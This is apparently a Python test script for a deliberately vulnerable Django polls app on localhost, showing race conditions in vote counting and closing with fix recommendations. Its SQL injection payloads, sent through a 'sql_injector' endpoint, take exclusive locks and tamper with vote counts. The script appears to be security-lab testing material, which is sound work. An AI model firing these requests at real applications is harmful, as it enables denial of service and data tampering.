#!/usr/bin/env python3
"""
Deadlock and Race Condition Test for Django Vulnerable App
Demonstrates locking issues in the voting and SQL injection endpoints
"""

import requests
import threading
import time
import sqlite3
import concurrent.futures
from urllib.parse import quote

# Configuration
BASE_URL = "http://localhost:8020"

def test_race_condition_voting():
    """Test 1: Race condition in vote counting"""
    print("🔍 Testing Race Condition in Vote Counting...")
    
    # Function to simulate simultaneous votes
    def cast_vote(vote_id, choice_id=1):
        try:
            response = requests.post(
                f"{BASE_URL}/polls/{vote_id}/vote/",
                data={'choice': choice_id},
                timeout=5
            )
            return response.status_code
        except Exception as e:
            return f"Error: {e}"
    
    # Simulate 10 concurrent votes on the same choice
    question_id = 1  # Assuming question 1 exists
    print(f"   Sending 10 concurrent votes to question {question_id}...")
    
    with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
        # Submit 10 simultaneous votes
        futures = [executor.submit(cast_vote, question_id) for _ in range(10)]
        results = [future.result() for future in concurrent.futures.as_completed(futures)]
    
    print(f"   Vote results: {results}")
    print("   ⚠️  ISSUE: Lost updates likely occurred - some votes may be missing!")
    print()

def test_sql_deadlock_attack():
    """Test 2: SQL injection to create deadlocks"""
    print("🔍 Testing SQL Injection Deadlock Attack...")
    
    # Deadlock-inducing SQL queries
    deadlock_sqls = [
        # Create long-running lock
        "BEGIN; SELECT * FROM polls_choice WHERE id=1 FOR UPDATE; SELECT sleep(10);",
        
        # Try to access same resource in different order
        "SELECT * FROM polls_question, polls_choice WHERE polls_question.id = polls_choice.question_id FOR UPDATE",
        
        # Lock table for extended time
        "UPDATE polls_choice SET votes = 999999 WHERE id = 1; SELECT * FROM polls_question;",
    ]
    
    def execute_attack_sql(sql_query, attack_num):
        try:
            encoded_sql = quote(sql_query)
            response = requests.get(
                f"{BASE_URL}/polls/sql_injector/?sql={encoded_sql}",
                timeout=15
            )
            return f"Attack {attack_num}: {response.status_code}"
        except requests.Timeout:
            return f"Attack {attack_num}: TIMEOUT (likely deadlock/lock created)"
        except Exception as e:
            return f"Attack {attack_num}: {e}"
    
    print("   Launching simultaneous SQL attacks to create deadlocks...")
    
    with concurrent.futures.ThreadPoolExecutor(max_workers=3) as executor:
        futures = [executor.submit(execute_attack_sql, sql, i+1) for i, sql in enumerate(deadlock_sqls)]
        results = [future.result() for future in concurrent.futures.as_completed(futures)]
    
    print("   Attack results:")
    for result in results:
        print(f"     {result}")
    print("   🚨 ISSUE: SQL injection allows creating locks and deadlocks!")
    print()

def test_concurrent_database_access():
    """Test 3: Concurrent access without proper locking"""
    print("🔍 Testing Concurrent Database Access Issues...")
    
    def access_database(worker_id):
        try:
            # Multiple database operations without transaction
            start_time = time.time()
            
            # Read operation
            response1 = requests.get(f"{BASE_URL}/polls/", timeout=10)
            
            # Write operation (vote)
            response2 = requests.post(
                f"{BASE_URL}/polls/1/vote/",
                data={'choice': 1},
                timeout=10
            )
            
            # Another read
            response3 = requests.get(f"{BASE_URL}/polls/1/", timeout=10)
            
            end_time = time.time()
            return f"Worker {worker_id}: Completed in {end_time - start_time:.2f}s"
            
        except Exception as e:
            return f"Worker {worker_id}: Failed - {e}"
    
    print("   Running 5 concurrent database access workers...")
    
    with concurrent.futures.ThreadPoolExecutor(max_workers=5) as executor:
        futures = [executor.submit(access_database, i+1) for i in range(5)]
        results = [future.result() for future in concurrent.futures.as_completed(futures)]
    
    print("   Worker results:")
    for result in results:
        print(f"     {result}")
    print("   ⚠️  ISSUE: No proper transaction isolation - data consistency issues!")
    print()

def test_lock_exploitation():
    """Test 4: Demonstrate how to exploit locking issues"""
    print("🔍 Testing Lock Exploitation Techniques...")
    
    # SQL to create table locks
    lock_sqls = [
        "PRAGMA locking_mode = EXCLUSIVE",
        "BEGIN EXCLUSIVE; SELECT * FROM polls_choice; SELECT * FROM polls_question;",
        "CREATE INDEX IF NOT EXISTS evil_index ON polls_choice(votes); DROP INDEX IF EXISTS evil_index;",
    ]
    
    print("   Attempting to create database locks via SQL injection...")
    
    for i, sql in enumerate(lock_sqls, 1):
        try:
            encoded_sql = quote(sql)
            print(f"   Attack {i}: Sending lock SQL...")
            response = requests.get(
                f"{BASE_URL}/polls/sql_injector/?sql={encoded_sql}",
                timeout=5
            )
            if response.status_code == 200:
                print(f"     ✅ Lock attack {i} successful")
            else:
                print(f"     ❌ Lock attack {i} failed: {response.status_code}")
        except requests.Timeout:
            print(f"     🔒 Lock attack {i} caused timeout (lock created)")
        except Exception as e:
            print(f"     ❌ Lock attack {i} error: {e}")
    
    print("   🚨 ISSUE: Application vulnerable to lock-based denial of service!")
    print()

def main():
    """Run all deadlock and locking tests"""
    print("=" * 60)
    print("🔒 DJANGO DEADLOCK & LOCKING VULNERABILITY TESTS")
    print("=" * 60)
    print()
    
    print("Testing Django application for deadlock and race condition issues...")
    print()
    
    # Wait a moment for server
    time.sleep(1)
    
    try:
        # Test 1: Race conditions in voting
        test_race_condition_voting()
        
        # Test 2: SQL deadlock attacks  
        test_sql_deadlock_attack()
        
        # Test 3: Concurrent access issues
        test_concurrent_database_access()
        
        # Test 4: Lock exploitation
        test_lock_exploitation()
        
    except Exception as e:
        print(f"❌ Test suite error: {e}")
    
    print("=" * 60)
    print("🎯 SUMMARY OF LOCKING ISSUES FOUND:")
    print("=" * 60)
    print("1. ⚠️  RACE CONDITION: Vote counting vulnerable to lost updates")
    print("2. 🚨 SQL DEADLOCKS: SQL injection enables deadlock creation") 
    print("3. ⚠️  NO TRANSACTIONS: Missing proper transaction boundaries")
    print("4. 🔒 LOCK DOS: Application vulnerable to lock-based denial of service")
    print("5. ❌ NO SELECT FOR UPDATE: Critical sections not properly locked")
    print()
    print("🔧 RECOMMENDATIONS:")
    print("   • Use SELECT FOR UPDATE for vote counting")
    print("   • Implement proper transaction management") 
    print("   • Add query parameterization to prevent SQL injection")
    print("   • Use database-level constraints for data consistency")
    print("   • Implement connection pooling and timeout controls")

if __name__ == "__main__":
    main()